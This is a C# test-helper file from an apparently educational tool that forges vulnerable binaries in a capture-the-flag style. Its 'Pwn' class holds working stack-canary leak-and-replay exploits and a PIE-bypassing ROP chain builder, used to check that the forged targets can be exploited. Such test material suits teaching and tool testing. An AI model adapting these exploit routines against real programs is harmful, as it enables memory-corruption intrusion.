// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using System.Diagnostics;
using System.Linq;
using System.Text;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// A throwaway working directory for a forged target, cleaned up when the test ends.
internal sealed class TempDir : IDisposable
{
    public string Root { get; } =
        System.IO.Path.Combine(System.IO.Path.GetTempPath(), "bbforge-" + Guid.NewGuid().ToString("N"));

    public TempDir() => Directory.CreateDirectory(Root);

    public void Dispose()
    {
        try { Directory.Delete(Root, recursive: true); } catch { /* best effort cleanup */ }
    }
}

// Lets the native tests ask whether the build toolchain is here, so they skip cleanly on a host
// without it (a Windows CI leg) instead of failing.
internal static class NativeTools
{
    public static bool Available(params string[] tools) => tools.All(CanRun);

    private static bool CanRun(string tool)
    {
        try
        {
            using var p = Process.Start(new ProcessStartInfo(tool, "--version")
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
            });
            if (p is null) return false;
            p.WaitForExit(3000);
            return true;
        }
        catch
        {
            return false;
        }
    }
}

// Stands in for the real process runner so the compiler wrapper's logic (the flags it passes, how it
// reads nm) can be driven on any host, Windows CI included, without a gcc on PATH. It answers from a
// per-program script and records every call so a test can assert on what gcc was asked to do.
internal sealed class FakeProcessRunner : IProcessRunner
{
    private readonly Func<string, IReadOnlyList<string>, ProcessOutcome> _respond;

    public List<(string File, IReadOnlyList<string> Args)> Calls { get; } = [];

    public FakeProcessRunner(Func<string, IReadOnlyList<string>, ProcessOutcome> respond) => _respond = respond;

    public ProcessOutcome Run(string file, IReadOnlyList<string> args)
    {
        Calls.Add((file, args));
        return _respond(file, args);
    }
}

// Stands in for the real sandbox runner so the host's logic (the nsjail argv it builds, how it forwards
// stdin and maps the outcome) can be driven on any host without nsjail. It records the one call so a test
// can assert on what nsjail was asked to do.
internal sealed class FakeSandboxRunner : ISandboxRunner
{
    private readonly SandboxOutcome _outcome;

    public (string File, List<string> Args, byte[] Stdin)? LastCall { get; private set; }
    public int LastWallClockMs { get; private set; }

    public FakeSandboxRunner(SandboxOutcome outcome) => _outcome = outcome;

    public SandboxOutcome Run(string file, IReadOnlyList<string> args, byte[] stdin, int wallClockMs)
    {
        LastCall = (file, args.ToList(), stdin);
        LastWallClockMs = wallClockMs;
        return _outcome;
    }
}

// Stands in for the real nsjail host so the network front (PwnConnection, PwnServer) can be driven on any
// host without a sandbox. It hands back a fixed result and records the bytes it was run with, so a test can
// assert the exploit reached the host verbatim.
internal sealed class FakeNativeHost : INativeHost
{
    private readonly HostResult _result;

    public string? LastElfPath { get; private set; }
    public byte[]? LastStdin { get; private set; }

    public FakeNativeHost(HostResult result) => _result = result;

    public HostResult Run(string elfPath, byte[] stdin)
    {
        LastElfPath = elfPath;
        LastStdin = stdin;
        return _result;
    }
}

// Stands in for a host whose run blows up (a crashed target, a broken sandbox), so a test can prove the
// server swallows one bad connection and keeps accepting instead of going down with it.
internal sealed class ThrowingNativeHost : INativeHost
{
    public HostResult Run(string elfPath, byte[] stdin) =>
        throw new InvalidOperationException("the target blew up");
}

// A compiler that skips the toolchain and hands back a fixed result, so the end-to-end forge logic can
// be tested on any host. It remembers the output directory it was asked to build into.
internal sealed class StubCompiler : INativeCompiler
{
    private readonly CompiledTarget _result;

    public string? LastOutputDir { get; private set; }

    public StubCompiler(CompiledTarget result) => _result = result;

    public CompiledTarget Compile(VulnerableTarget target, string outputDir)
    {
        LastOutputDir = outputDir;
        return _result;
    }
}

// The shared plumbing for the native integration tests: running a forged target and talking to it over
// its pipes. Kept here so the canary (Phase 2) and ROP (Phase 3) exploits reuse the exact same leak and
// replay, and only differ in what they place at the return address.
internal static class Pwn
{
    public static byte[] P64(ulong value) => BitConverter.GetBytes(value);

    public static Process Start(string exePath)
    {
        var p = new Process
        {
            StartInfo = new ProcessStartInfo(exePath)
            {
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
            },
        };
        p.Start();
        return p;
    }

    // Send the whole payload at once, read everything back, return the output and the exit code.
    public static (string Output, int ExitCode) RunOnce(string exePath, byte[] stdin)
    {
        using var p = Start(exePath);
        using (var input = p.StandardInput.BaseStream)
            input.Write(stdin, 0, stdin.Length);
        var output = p.StandardOutput.ReadToEnd();
        p.WaitForExit(2000);
        return (output, p.ExitCode);
    }

    // The two-stage canary exploit, shared by Phase 2 and Phase 3: clobber the canary's null LSB so the
    // echo spills its 7 secret bytes, rebuild the canary, then overflow for real with the canary replayed
    // and the given bytes placed from the return address onward (a bare &win for Phase 2, a ROP chain for
    // Phase 3). The canary is random per run and ~3% of the time a leaked byte is null and truncates the
    // echo, so each attempt uses a fresh process. Returns true once the target prints its flag.
    public static bool LeakReplayExploit(ForgedTarget t, byte[] fromReturn, int attempts = 12)
    {
        var c = t.CanaryOffset!.Value;
        for (var i = 0; i < attempts; i++)
        {
            using var p = Start(t.ElfPath);
            var stdin = p.StandardInput.BaseStream;
            var stdout = p.StandardOutput.BaseStream;

            var stage1 = new byte[c + 1];
            Array.Fill(stage1, (byte)'A');
            stage1[c] = (byte)'B';
            stdin.Write(stage1); stdin.Flush();

            var echo = ReadN(stdout, c + 8, 2000);
            if (echo.Length < c + 8)
                continue;

            var canary = new byte[8];               // low byte stays 0x00
            Array.Copy(echo, c + 1, canary, 1, 7);

            var payload = new byte[t.ReturnOffset + fromReturn.Length];
            Array.Fill(payload, (byte)'A', 0, c);
            canary.CopyTo(payload, c);
            Array.Fill(payload, (byte)'B', c + 8, t.ReturnOffset - (c + 8));   // over the saved frame pointer
            fromReturn.CopyTo(payload, t.ReturnOffset);
            stdin.Write(payload); stdin.Flush(); stdin.Close();

            var rest = ReadAll(stdout, 2000);
            var all = new byte[echo.Length + rest.Length];
            echo.CopyTo(all, 0);
            rest.CopyTo(all, echo.Length);
            p.WaitForExit(2000);

            if (Encoding.ASCII.GetString(all).Contains(t.Flag, StringComparison.Ordinal))
                return true;
        }

        return false;
    }

    // The Phase 4 exploit against a PIE target: a minimal stage 1 so the one fixed-length leak dumps the
    // live stack, recover the canary and a saved return address from it, subtract the known image offset
    // to get the randomised base, turn win() and the gadget offsets into runtime addresses, and only then
    // fire the ROP chain. Returns true once the flag prints.
    public static bool LeakComputeRop(ForgedTarget t, int attempts = 4)
    {
        var c = t.CanaryOffset!.Value;
        var mainReturn = (ulong)t.MainReturnOffset!.Value;
        for (var i = 0; i < attempts; i++)
        {
            using var p = Start(t.ElfPath);
            var stdin = p.StandardInput.BaseStream;
            var stdout = p.StandardOutput.BaseStream;

            stdin.Write([(byte)'A']); stdin.Flush();              // minimal stage 1
            var leak = ReadN(stdout, t.ReturnOffset + 8, 2000);
            if (leak.Length < t.ReturnOffset + 8)
                continue;

            var canary = leak[c..(c + 8)];                        // full 8 bytes, null byte included
            var leakedReturn = BitConverter.ToUInt64(leak, t.ReturnOffset);
            var imageBase = leakedReturn - mainReturn;
            var win = imageBase + t.WinAddress;                   // offsets -> runtime addresses
            var popRdi = imageBase + t.GadgetAddresses[0];
            var popRsi = imageBase + t.GadgetAddresses[1];

            var chain = Concat(
                P64(popRdi), P64(t.WinArgs[0]),
                P64(popRsi), P64(t.WinArgs[1]),
                P64(win));

            var payload = new byte[t.ReturnOffset + chain.Length];
            Array.Fill(payload, (byte)'A', 0, c);
            canary.CopyTo(payload, c);
            Array.Fill(payload, (byte)'B', c + 8, t.ReturnOffset - (c + 8));
            chain.CopyTo(payload, t.ReturnOffset);
            stdin.Write(payload); stdin.Flush(); stdin.Close();

            var rest = ReadAll(stdout, 2000);
            var all = new byte[leak.Length + rest.Length];
            leak.CopyTo(all, 0);
            rest.CopyTo(all, leak.Length);
            p.WaitForExit(2000);

            if (Encoding.ASCII.GetString(all).Contains(t.Flag, StringComparison.Ordinal))
                return true;
        }

        return false;
    }

    public static byte[] Concat(params byte[][] parts) => parts.SelectMany(p => p).ToArray();

    // Read up to n bytes, giving up after the timeout (the target has flushed and is blocked on its next
    // read, so the leak bytes are already waiting).
    public static byte[] ReadN(Stream s, int n, int timeoutMs)
    {
        var buf = new byte[n];
        var got = 0;
        var deadline = Environment.TickCount64 + timeoutMs;
        while (got < n)
        {
            var remaining = (int)(deadline - Environment.TickCount64);
            if (remaining <= 0) break;
            using var cts = new CancellationTokenSource(remaining);
            int r;
            try { r = s.ReadAsync(buf.AsMemory(got, n - got), cts.Token).AsTask().GetAwaiter().GetResult(); }
            catch (OperationCanceledException) { break; }
            if (r == 0) break;
            got += r;
        }
        if (got == n) return buf;
        var trimmed = new byte[got];
        Array.Copy(buf, trimmed, got);
        return trimmed;
    }

    public static byte[] ReadAll(Stream s, int timeoutMs)
    {
        using var ms = new MemoryStream();
        var chunk = new byte[256];
        var deadline = Environment.TickCount64 + timeoutMs;
        while (true)
        {
            var remaining = (int)(deadline - Environment.TickCount64);
            if (remaining <= 0) break;
            using var cts = new CancellationTokenSource(remaining);
            int r;
            try { r = s.ReadAsync(chunk, cts.Token).AsTask().GetAwaiter().GetResult(); }
            catch (OperationCanceledException) { break; }
            if (r == 0) break;
            ms.Write(chunk, 0, r);
        }
        return ms.ToArray();
    }
}
